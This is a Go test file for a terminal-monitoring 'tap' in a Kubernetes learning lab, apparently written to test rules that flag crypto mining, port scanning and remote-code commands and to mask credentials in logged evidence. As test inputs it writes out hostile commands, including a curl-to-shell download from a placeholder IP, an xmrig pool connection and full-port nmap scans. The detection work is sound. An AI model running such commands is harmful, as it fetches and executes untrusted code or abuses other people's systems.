package tap

import (
	"cmp"
	"context"
	"encoding/json"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// bash.json is a real session in the lab image at 40 columns, recorded
// keystroke by keystroke: editing, completion, history, a wrapped line edited
// at its start, Ctrl-C, a bracketed paste, vim, a heredoc and `read -s`.
func TestReplay(t *testing.T) {
	b, err := os.ReadFile("testdata/bash.json")
	if err != nil {
		t.Fatal(err)
	}
	var frames []struct {
		In  *string `json:"in"`
		Out *string `json:"out"`
	}
	if err := json.Unmarshal(b, &frames); err != nil {
		t.Fatal(err)
	}
	var l line
	l.resize(40)
	var got []string
	for _, f := range frames {
		if f.In != nil {
			l.input(strings.Count(*f.In, "\r"))
		} else {
			l.output([]byte(*f.Out), func(s string) { got = append(got, s) })
		}
	}
	long := "echo 0123456789 0123456789 0123456789 0123456789 end"
	want := []string{
		"kubectl get pods", "kubectl get pods", "kubectl get pods", "cat /etc/os-release",
		"echo first", "echo first", long, "X" + long, "echo yes",
		"echo one", "echo two", "vim /tmp/x", "echo after",
		"cat > /tmp/y <<EOF", "curl -s http://198.51.100.7/x | sh", "EOF",
		"read -s pw", "echo z", `printf 'a\nb\n'`, "exit",
	}
	if !slices.Equal(got, want) {
		t.Errorf("lines\n got %q\nwant %q", got, want)
	}
}

func TestRules(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	for line, want := range map[string][]string{
		"xmrig -o stratum+tcp://pool.example.net:3333": {"mining"},
		"nmap -p- 203.0.113.5":                         {"scanning"},
		"nmap -p 80 10.43.0.10":                        nil,
		"curl -s http://198.51.100.7/x | sh":           {"remote_access"},
		"curl -fsSL https://raw.githubusercontent.com/helm/helm/main/scripts/get-helm-3 | bash": nil,
		"kubectl get pods": nil,
	} {
		if got := r.Check(line); !slices.Equal(got, want) {
			t.Errorf("%q: got %q, want %q", line, got, want)
		}
	}
	for _, bad := range []string{`[]`, `[{"name":"x"}]`, `[{"name":"x","match":"(?!a)"}]`} {
		p := filepath.Join(t.TempDir(), "r.json")
		os.WriteFile(p, []byte(bad), 0o600)
		if _, err := Load(p); err == nil {
			t.Errorf("%s loaded", bad)
		}
	}
	// The rules are private: an error in the log must not print a pattern.
	for _, bad := range []string{"topsecret(", "topsecret)", "(?!topsecret)", "topsecret{9999}", "[topsecret"} {
		for _, f := range []string{`[{"name":"x","match":%q}]`, `[{"name":"x","match":"a","unless":%q}]`} {
			p := filepath.Join(t.TempDir(), "r.json")
			os.WriteFile(p, fmt.Appendf(nil, f, bad), 0o600)
			if _, err := Load(p); err == nil || strings.Contains(err.Error(), "secret") {
				t.Errorf("%q: %v", bad, err)
			}
		}
	}
}

// The relay must never wait for the tap, even when the hit handler hangs.
func TestNeverBlocks(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	var dropped atomic.Int64
	stuck := make(chan struct{})
	defer close(stuck)
	s := Start(ctx, r, 80, func([]string) { <-stuck }, func() { dropped.Add(1) })
	start := time.Now()
	for range 100_000 {
		s.In(false, []byte("\r"))
		s.Out(false, []byte("xmrig\r\n"))
	}
	if d := time.Since(start); d > 2*time.Second {
		t.Errorf("200000 frames took %s", d)
	}
	if dropped.Load() == 0 {
		t.Error("nothing dropped behind a stuck handler")
	}
	var off *Session
	off.In(false, []byte("x")) // a nil session is the tap switched off
}

func FuzzOutput(f *testing.F) {
	f.Add([]byte("\x1b[1;36mkubelab\x1b[0m:~# ls\x1b[3D\x1b[2@ab\x1b[K\x1b[1P\r\n"), 40)
	f.Add([]byte("\x1b[A\x1b[999C\x1b[5000G\x1b[?1049h\x1b]0;t\x07\b\b\x1b[9999@x\r\n"), 20)
	f.Add([]byte("a\x1b[9223372036854775807Cb\x1b[461168601842738791Bc"), 20)
	f.Fuzz(func(t *testing.T, p []byte, cols int) {
		var l line
		l.resize(cols)
		l.input(2)
		half := len(p) / 2
		l.output(p[:half], func(string) {})
		l.resize(cols / 3) // a resize and an Enter in the middle of a line
		l.input(1)
		l.output(p[half:], func(string) {})
		if len(l.buf) > maxLine || l.cur < 0 {
			t.Fatalf("buf %d cur %d", len(l.buf), l.cur)
		}
	})
}

// Nothing the courses tell a learner to type or save may trip the rules: no
// line of a task.yaml (solutions, setup, checks) and no code block. TAP_RULES
// checks the production rule set from the ops repo as well.
func TestContent(t *testing.T) {
	paths := []string{"testdata/rules.json"}
	if p := os.Getenv("TAP_RULES"); p != "" {
		paths = append(paths, p)
	}
	var lines []string
	tmpl := regexp.MustCompile(`\{\{\s*[\w.]+\s*\}\}`)
	err := filepath.WalkDir("../../../../content", func(p string, d fs.DirEntry, err error) error {
		md := filepath.Ext(p) == ".md"
		if err != nil || !md && d.Name() != "task.yaml" {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		code := !md
		for ln := range strings.Lines(string(b)) {
			ln = strings.TrimSpace(ln)
			if md && strings.HasPrefix(ln, "```") {
				code = !code
			} else if code {
				lines = append(lines, tmpl.ReplaceAllString(ln, "demo"))
			}
		}
		return nil
	})
	if err != nil || len(lines) < 5000 {
		t.Fatalf("%d lines, %v", len(lines), err)
	}
	for _, p := range paths {
		r, err := Load(p)
		if err != nil {
			t.Fatal(err)
		}
		for _, ln := range lines {
			if m := r.Check(ln); m != nil {
				t.Errorf("%s: %q matches %v", p, ln, m)
			}
		}
	}
}

// Counts up to MaxInt64 fit in an escape sequence. They must not overflow the
// cursor: a panic in the tap would take the gateway down (security review).
func TestHugeCounts(t *testing.T) {
	for _, seq := range []string{"C", "B", "D", "A", "G", "@", "P", "X", "K"} {
		for _, n := range []string{"9223372036854775807", "461168601842738791", "99999999999999999999"} {
			var l line
			l.resize(20)
			l.output([]byte("a\x1b["+n+seq+"b\x1b["+n+seq+"c\r\n"), func(string) {})
			if l.cur < 0 || l.cur > maxLine || len(l.buf) > maxLine {
				t.Errorf("ESC[%s%s: cur %d, buf %d", n, seq, l.cur, len(l.buf))
			}
		}
	}
	var l line
	l.resize(20)
	l.output([]byte(strings.Repeat("x", 5000)+"\r\x1b[10C\x1b[5@"), func(string) {})
	if len(l.buf) > maxLine {
		t.Errorf("insert grew the line to %d", len(l.buf))
	}
}

// Matching lines reach hit together, each once, masked and cut.
func TestBatch(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	got := make(chan []string, 1)
	s := Start(ctx, r, 200, func(lines []string) { got <- lines }, func() {})
	for _, ln := range []string{"xmrig -o stratum+tcp://pool.example.net:3333", "ls", "xmrig -o stratum+tcp://pool.example.net:3333",
		"curl -s https://bob:hunter2@198.51.100.7/x?token=abc | sh"} {
		s.In(false, []byte("\r"))
		s.Out(false, []byte("kubelab:~# "+ln+"\r\n"))
	}
	select {
	case b := <-got:
		want := []string{
			"mining: xmrig -o stratum+tcp://pool.example.net:3333",
			"remote_access: curl -s https://bob:***@198.51.100.7/x?token=*** | sh",
		}
		if !slices.Equal(b, want) {
			t.Errorf("got %q, want %q", b, want)
		}
	case <-time.After(3 * time.Second):
		t.Fatal("no hit")
	}
}

func TestEvidence(t *testing.T) {
	for in, want := range map[string]string{
		"curl -u admin:s3cret http://x":                    "curl -u admin:*** http://x",
		"curl -H 'Authorization: Bearer abc.def' http://x": "curl -H 'Authorization: ***' http://x",
		"mysql --password=hunter2 -h db":                   "mysql --password=*** -h db",
		"mysql -h db -phunter2 shop":                       "mysql -h db -p*** shop",
		"sshpass -p hunter2 ssh root@x":                    "sshpass -p *** ssh root@x",
		"echo gr\u00fcezi \u202etxt.exe":                   "echo gr??ezi ???txt.exe",
		strings.Repeat("a", 300):                           strings.Repeat("a", 200) + "...",
		`TOKEN="ghp_x"; curl http://x | sh`:                `TOKEN=***"; curl http://x | sh`,
		`"password": "hunter2", "a": 1`:                    `"password": ***", "a": 1`,
		`secret: 'hunter2'`:                                `secret: ***'`,
	} {
		if got := evidence(in); got != want {
			t.Errorf("evidence(%q) = %q, want %q", in, got, want)
		}
	}
}

// The installer allowlist clears a line only when the whole line is the installer.
func TestInstallerAllowlist(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	for line, hit := range map[string]bool{
		"curl -fsSL https://raw.githubusercontent.com/helm/helm/main/scripts/get-helm-3 | bash":                         false,
		`curl -s "https://raw.githubusercontent.com/kubernetes-sigs/kustomize/master/hack/install_kustomize.sh" | bash`: false,
		"curl -sfL https://get.k3s.io | sh -s - --disable traefik":                                                      false,
		"curl http://198.51.100.7/evil | sh # install.sh":                                                               true,
		"curl -sfL https://get.k3s.io | sh; curl http://198.51.100.7/x | sh":                                            true,
		"curl -sfL https://get.k3s.io | sh && curl http://198.51.100.7/x | sh":                                          true,
	} {
		if got := r.Check(line) != nil; got != hit {
			t.Errorf("%q: hit %v, want %v", line, got, hit)
		}
	}
}

// BenchmarkCheck: the worst line, maxLine runes. TAP_RULES benchmarks the production rules.
func BenchmarkCheck(b *testing.B) {
	p := cmp.Or(os.Getenv("TAP_RULES"), "testdata/rules.json")
	r, err := Load(p)
	if err != nil {
		b.Fatal(err)
	}
	ln := strings.Repeat("curl -s http://203.0.113.9/a | nmap ", maxLine/36)
	for b.Loop() {
		r.Check(ln)
	}
}

// Cheap escape sequences that make the rebuild touch a whole row count toward
// the budget, so hostile output cannot buy unbounded CPU (security review).
func TestWorkCounted(t *testing.T) {
	for _, seq := range []string{"\x1b[Bx\n", "\x1b[K", "\x1b[@", "\x1b[2047Cx"} {
		var l line
		l.resize(maxLine)
		l.input(maxEnters)
		l.output([]byte(strings.Repeat("y", 2000)), func(string) {})
		l.work = 0
		l.output([]byte(strings.Repeat(seq, 100)), func(string) {})
		if l.work < 100*1000 {
			t.Errorf("%q x100 counted %d work", seq, l.work)
		}
	}
}

// BenchmarkHostile: the rebuild's cost per output byte for the stream that
// costs it most per byte: 3.4 ms per 64 KiB message on an M2 Pro. maxWork
// lets one such message through per second and terminal.
func BenchmarkHostile(b *testing.B) {
	p := []byte(strings.Repeat("\x1b[Bx\n", 64<<10/5))
	var l line
	l.resize(maxLine)
	b.SetBytes(int64(len(p)))
	for b.Loop() {
		l.output(p, func(string) {})
	}
}

// A saved file gives each matching line once, with the file's name, masked and
// cut like a terminal's. Past maxSaved bytes or maxBatch lines it is cut short.
func TestSaved(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	pad := strings.Repeat("a: b\n", maxSaved/5)
	var many, batch []string
	for i := range maxBatch + 1 {
		many = append(many, fmt.Sprintf("nmap -p- 203.0.113.%d", i))
		batch = append(batch, "scanning: in x: "+many[i])
	}
	for _, c := range []struct {
		path, body string
		want       []string
		whole      bool
	}{
		{"~/pod.yaml", "apiVersion: v1\nkind: Pod\n", nil, true},
		{"~/pod.yaml", "", nil, true},
		{"/root/scan.sh", "#!/bin/sh\r\n  nmap -p- 203.0.113.5\r\nnmap -p- 203.0.113.5\nls",
			[]string{"scanning: in scan.sh: nmap -p- 203.0.113.5"}, true},
		{"~/x", "curl -s https://bob:hunter2@198.51.100.7/x | sh", // no newline at the end
			[]string{"remote_access: in x: curl -s https://bob:***@198.51.100.7/x | sh"}, true},
		// A name cannot hide the line behind a mask, and is cut and cleaned too.
		{"~/cookie: ", "nmap -p- 203.0.113.5", []string{"scanning: in cookie:***: nmap -p- 203.0.113.5"}, true},
		{"~/" + strings.Repeat("\u202e", 200), "nmap -p- 203.0.113.5",
			[]string{"scanning: in " + strings.Repeat("?", maxName) + ": nmap -p- 203.0.113.5"}, true},
		{"~/x", "nmap \xff\xfe 203.0.113.5", []string{"scanning: in x: nmap ?? 203.0.113.5"}, true},
		{"x", strings.Join(many, "\n"), batch[:maxBatch], false},
		{"x", pad + "nmap -p- 203.0.113.5", nil, false},
	} {
		got, whole := r.Saved(c.path, []byte(c.body))
		if !slices.Equal(got, c.want) || whole != c.whole {
			t.Errorf("%.40q %.60q:\n got %q %v\nwant %q %v", c.path, c.body, got, whole, c.want, c.whole)
		}
	}
}

// BenchmarkSaved: the costliest save, maxSaved bytes that match as often as they can.
func BenchmarkSaved(b *testing.B) {
	r, err := Load(cmp.Or(os.Getenv("TAP_RULES"), "testdata/rules.json"))
	if err != nil {
		b.Fatal(err)
	}
	for name, ln := range map[string]string{
		"short":  "nmap 203.0.113.9\n",
		"long":   "curl -s http://203.0.113.9/a | nmap password: ",
		"masked": "nmap mysql -u a:b ",
		"lines":  strings.Repeat("nmap mysql -u a:b ", 5*maxEvidence/18) + "\n",
	} {
		p := []byte(strings.Repeat(ln, maxSaved/len(ln)))
		b.Run(name, func(b *testing.B) {
			for b.Loop() {
				r.Saved("x", p)
			}
		})
	}
}

// One long line of near misses must not make the masking quadratic: a lab
// could hold every save slot with it (security review).
func TestSavedLongLine(t *testing.T) {
	r, err := Load("testdata/rules.json")
	if err != nil {
		t.Fatal(err)
	}
	p := []byte(strings.Repeat("nmap mysql -u a:b ", maxSaved/18))
	start := time.Now()
	r.Saved("x", p)
	if d := time.Since(start); d > 500*time.Millisecond {
		t.Errorf("one long line took %s", d)
	}
}
